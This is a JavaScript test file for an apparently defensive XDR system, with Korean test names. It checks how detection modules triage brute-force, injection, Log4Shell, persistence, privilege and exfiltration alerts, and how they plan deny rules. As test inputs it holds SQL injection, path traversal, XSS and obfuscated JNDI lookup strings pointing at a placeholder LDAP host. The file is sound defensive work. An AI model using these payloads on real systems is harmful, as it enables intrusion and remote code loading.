import assert from 'node:assert/strict';
import { readFile } from 'node:fs/promises';
import { test } from 'node:test';
import { decide as bruteForce } from '../xdr/brute-force/decide.mjs';
import { decide as webInjection } from '../xdr/web-injection/decide.mjs';
import { decide as knownCve } from '../xdr/known-cve/decide.mjs';
import { decide as persistence } from '../xdr/persistence/decide.mjs';
import { decide as privilege } from '../xdr/privilege/decide.mjs';
import { decide as exfiltration } from '../xdr/exfiltration/decide.mjs';
import { matchDenyRule, planResponse } from '../xdr/lib/respond.mjs';

const fixture = async key => JSON.parse(await readFile(new URL(`../xdr/fixtures/${key}.json`, import.meta.url), 'utf8'));
const MODULES = { 'brute-force': bruteForce, 'web-injection': webInjection,
  'known-cve': knownCve, persistence, privilege, exfiltration };
const alert = (mitre, level, description, data = {}) => ({ id: 'x', rule: { mitre, level, description }, data });

test('XDR: decide.mjs는 import·require·파일·네트워크 없이 혼자 계산한다', async () => {
  for (const key of Object.keys(MODULES)) {
    const source = await readFile(new URL(`../xdr/${key}/decide.mjs`, import.meta.url), 'utf8');
    assert.doesNotMatch(source, /^\s*import\s|\bimport\s*\(|\brequire\s*\(|\bfetch\s*\(|node:fs|process\./mu, key);
  }
});

test('XDR: 시험 경보에서 정상 이벤트(MITRE 표시 없음)는 막지 않고, 막는 건 모두 확신도 0.85 이상', async () => {
  for (const [key, decide] of Object.entries(MODULES)) {
    const { alerts } = await fixture(key);
    for (const item of alerts) {
      const out = decide(item);
      assert.ok(['block', 'alert', 'record'].includes(out.action));
      assert.ok(out.confidence >= 0 && out.confidence <= 1 && typeof out.reason === 'string' && out.reason);
      const expected = out.confidence >= 0.85 ? 'block' : out.confidence >= 0.5 ? 'alert' : 'record';
      assert.equal(out.action, expected, `${item.id} 문턱과 행동이 일치`);
      if (!(item.rule.mitre ?? []).length || item.rule.level <= 3) assert.equal(out.action, 'record', `${item.id} 정상 이벤트`);
    }
  }
});

test('XDR-01: 처음 보는 경보도 신호의 세기로 판단한다', () => {
  assert.equal(bruteForce(alert(['T1110'], 13, '로그인 실패 200건, 성공 없음', { srcip: '192.0.2.9', count: '200' })).action, 'block');
  assert.equal(bruteForce(alert(['T1110.003'], 11, '같은 비밀번호로 여러 계정에 실패', { accounts: 'a,b,c,d,e,f' })).action, 'block');
  assert.equal(bruteForce(alert(['T1110'], 9, '로그인 실패 2건 뒤에 성공했습니다.', { count: '2' })).action, 'alert');
  // 성공 뒤에도 실패가 많으면 여전히 막는다(대량 대입 끝에 뚫린 경우).
  assert.equal(bruteForce(alert(['T1110'], 12, '로그인 실패 80건 뒤에 성공했습니다.', { count: '80' })).action, 'block');
  assert.equal(bruteForce(alert([], 3, '로그인이 성공했습니다.')).action, 'record');
  assert.equal(bruteForce(alert([], 4, '로그인 실패 1건 뒤에 성공했습니다.', { count: '1' })).action, 'record');
});

test('XDR-02: 실제 주입 형태와 정상 검색을 가른다', () => {
  const sqli = encodeURIComponent("1' OR 1=1 --");
  assert.equal(webInjection(alert(['T1190'], 12, '반복 요청', { url: `/notes?q=${sqli}`, count: '30' })).action, 'block');
  assert.equal(webInjection(alert(['T1190'], 11, '반복 요청', { url: '/files?p=../../../etc/x', count: '9' })).action, 'block');
  assert.equal(webInjection(alert(['T1190'], 8, '한 번', { url: `/notes?q=${sqli}`, count: '1' })).action, 'alert');
  assert.equal(webInjection(alert([], 3, '검색', { url: '/search?q=select-course' })).action, 'record');
  // MITRE 표시가 없어도 실제 주입이 반복되면 적어도 알림.
  assert.notEqual(webInjection(alert([], 5, '요청', { url: '/s?q=<script>x</script>', count: '12' })).action, 'record');
});

test('XDR: 망가진 경보에도 예외 없이 record로 답한다', () => {
  for (const decide of Object.values(MODULES)) {
    for (const bad of [null, undefined, {}, { rule: null }, { rule: { level: 'x', mitre: 'T1110' }, data: { count: {} } }]) {
      const out = decide(bad);
      assert.equal(out.action, 'record');
    }
  }
});

test('XDR 대응: 차단 후보만 만료 시각·근거 경보가 붙은 거부 규칙이 되고, 정상 사용자 주소는 막지 않는다', async () => {
  const now = Date.parse('2026-12-07T00:00:00Z');
  for (const [key, decide] of Object.entries(MODULES)) {
    const { alerts } = await fixture(key);
    const decisions = alerts.map(item => decide(item));
    const plan = planResponse(key, alerts, decisions, now);
    const normal = alerts.filter(a => !(a.rule.mitre ?? []).length).map(a => a.data);
    assert.ok(plan.rules.length > 0);
    for (const rule of plan.rules) {
      for (const data of normal) {
        assert.equal(matchDenyRule([rule], data, now), null, `${key}: 정상 활동 ${data.srcip}은 걸리지 않아야 함`);
      }
      assert.ok(Date.parse(rule.expiresAt) > now && rule.evidenceAlertIds.length > 0);
    }
    assert.equal(plan.logLines.length, decisions.filter(d => d.action !== 'record').length);
    assert.ok(matchDenyRule(plan.rules, plan.rules[0].match, now));
    assert.equal(matchDenyRule(plan.rules, plan.rules[0].match, now + 2 * 60 * 60 * 1000), null, '만료 뒤에는 풀림');
  }
  // 같은 주소가 정상 활동도 했다면 차단하지 않고 보류한다.
  const mixed = [alert(['T1110'], 12, '로그인 실패 50건', { srcip: '192.0.2.77', count: '50' }),
    alert([], 3, '로그인이 성공했습니다.', { srcip: '192.0.2.77' })];
  const plan = planResponse('brute-force', mixed, mixed.map(item => bruteForce(item)), now);
  assert.equal(plan.rules.length, 0);
  assert.equal(plan.skipped.length, 1);
});

test('XDR 캠페인: 같은 주소의 여러 갈래 공격·끈질긴 애매한 시도는 묶어서 막고, 정상 주소·시간 창 밖은 올리지 않는다', async () => {
  const { correlate } = await import('../xdr/lib/campaign.mjs');
  const now = Date.parse('2026-12-07T00:00:00Z');
  const at = minutes => new Date(Date.parse('2026-09-27T09:00:00+09:00') + minutes * 60_000).toISOString();
  const entry = (moduleKey, id, ip, minutes, action, mitre = ['T1110']) => ({ moduleKey,
    alert: { id, timestamp: at(minutes), rule: { mitre }, data: { srcip: ip } }, decision: { action, confidence: action === 'block' ? 0.9 : 0.55 } });

  // 시험 경보 전체: 무차별 로그인과 웹 주입을 함께 한 주소 하나가 잡힌다.
  const entries = [];
  for (const key of ['brute-force', 'web-injection']) {
    const decide = MODULES[key];
    for (const item of (await fixture(key)).alerts) entries.push({ moduleKey: key, alert: item, decision: decide(item) });
  }
  const found = correlate(entries, { now });
  assert.deepEqual(found.map(c => c.match.srcip), ['203.0.113.10']);
  assert.match(found[0].reason, /multi_vector/u);

  // 한 건씩은 애매해도 1시간 안에 3건이 쌓이면 캠페인으로 막는다.
  const persistent = correlate([0, 20, 40].map((m, i) => entry('brute-force', `p${i}`, '192.0.2.200', m, 'alert')), { now });
  assert.equal(persistent.length, 1);
  assert.match(persistent[0].reason, /persistent/u);
  // 시간 창 밖으로 흩어지면 올리지 않는다.
  assert.equal(correlate([0, 70, 140].map((m, i) => entry('brute-force', `s${i}`, '192.0.2.201', m, 'alert')), { now }).length, 0);
  // 정상 활동이 섞인 주소는 여러 갈래여도 올리지 않는다.
  assert.equal(correlate([entry('brute-force', 'n1', '192.0.2.202', 0, 'block'), entry('web-injection', 'n2', '192.0.2.202', 5, 'alert', ['T1190']),
    entry('brute-force', 'n3', '192.0.2.202', 6, 'record', [])], { now }).length, 0);
});

test('XDR-03: 우회 표기한 조회 구문도 막고, 이름만 언급한 요청은 알림으로 둔다', () => {
  for (const payload of ['${${lower:j}ndi:ldap://192.0.2.9/x}', '${${::-j}${::-n}di:rmi://192.0.2.9/x}', '%24%7Bjndi%3Aldap%3A%2F%2F192.0.2.9%2Fx%7D']) {
    assert.equal(knownCve(alert(['T1190'], 5, '요청', { useragent: payload })).action, 'block', payload);
  }
  assert.equal(knownCve(alert(['T1190'], 6, '검색어에 글자만 있습니다', { url: '/s?q=jndi-note' })).action, 'alert');
});

test('XDR-04~06: 처음 보는 경보도 신호 조합으로 가른다', () => {
  assert.equal(persistence(alert(['T1053'], 11, '처음 보는 예약 작업이 등록됐습니다.', { path: 'C:\\Users\\u\\AppData\\Local\\Temp\\x.exe' })).action, 'block');
  assert.equal(persistence(alert(['T1543'], 12, '서비스가 서명된 채 그대로입니다.', {})).action, 'alert');
  assert.equal(privilege(alert(['T1078'], 12, '계정이 처음 보는 주소에서 관리자 그룹에 추가됐습니다.', { group: 'administrators' })).action, 'block');
  assert.equal(privilege(alert(['T1068'], 12, '권한 상승 창이 뜨고 취소됐습니다.')).action, 'alert');
  assert.equal(exfiltration(alert(['T1048'], 12, '처음 보는 목적지로 전송', { bytes: '900000000' })).action, 'block');
  assert.equal(exfiltration(alert(['T1048'], 12, '처음 보는 목적지로 전송', { bytes: '4000' })).action, 'alert');
});

test('XDR 대응: 권한은 계정+주소, 유출은 목적지만 좁게 막는다', async () => {
  const now = Date.parse('2026-12-11T00:00:00Z');
  const plan = async key => { const { alerts } = await fixture(key); return planResponse(key, alerts, alerts.map(a => MODULES[key](a)), now).rules; };
  const sessions = await plan('privilege');
  assert.ok(matchDenyRule(sessions, { srcuser: 'user01', srcip: '203.0.113.11' }, now));
  assert.equal(matchDenyRule(sessions, { srcuser: 'user01', srcip: '192.0.2.76' }, now), null, '평소 주소의 user01은 유지');
  const targets = await plan('exfiltration');
  assert.ok(matchDenyRule(targets, { dstip: '203.0.113.50' }, now));
  assert.equal(matchDenyRule(targets, { dstip: '192.0.2.10', srcip: '192.0.2.20' }, now), null, '평소 목적지는 유지');
});
